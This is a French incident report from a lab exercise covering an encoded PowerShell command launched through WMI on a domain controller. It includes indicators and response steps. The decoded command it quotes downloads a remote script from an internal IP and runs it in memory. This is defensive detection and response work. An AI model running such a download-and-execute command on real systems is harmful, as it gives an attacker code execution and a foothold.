# IR-001 — PowerShell encodé lancé par WMI sur le contrôleur de domaine

*Exercice de lab. Rapport révisé le 27/12/2026 à partir de la capture conservée.*

## Résumé
Sur **DC01**, `WmiPrvSE.exe` a lancé PowerShell avec une commande encodée qui télécharge et exécute un script en mémoire.

## Gravité
**Critique** : exécution de code sur un contrôleur de domaine.

## Preuve (`screenshots/wazuh_alert_wmi_powershell.png`, Sysmon 1)
| Champ | Valeur |
|---|---|
| Hôte | DC01 |
| Parent | `C:\Windows\System32\wbem\wmiprvse.exe -secured -Embedding` |
| Processus | `powershell.exe -nop -w hidden -enc …` |
| Intégrité | High |
| LogonId | 0x5907e |

## Commande décodée
```text
IEX (New-Object Net.WebClient).DownloadString('http://10.0.0.88/beacon.ps1')
```

## Indicateurs
- IP : `10.0.0.88`
- URL : `http://10.0.0.88/beacon.ps1`

## Analyse
- `-nop -w hidden` et l'encodage visent la discrétion.
- Le `LogonId` est celui de la session interactive des autres scénarios : la commande WMI a probablement été lancée localement sur DC01. Aucun mouvement latéral n'est démontré.
- Non établi : réussite du téléchargement, contenu de `beacon.ps1`, processus enfants.

## Non relevé
Horodatage, identifiant de la règle déclenchée, connexions réseau (Sysmon 3).

## Actions recommandées
1. Isoler DC01 et bloquer 10.0.0.88 sur pfSense.
2. Conserver la mémoire et les journaux avant tout redémarrage.
3. Chercher les connexions vers 10.0.0.88 (Sysmon 3, pfSense) et les blocs de script (4104).
4. Réinitialiser les identifiants d'administration ; envisager la double réinitialisation de `krbtgt` si la compromission est confirmée.
5. Chercher la persistance : tâches planifiées, services, abonnements WMI, nouveaux comptes.
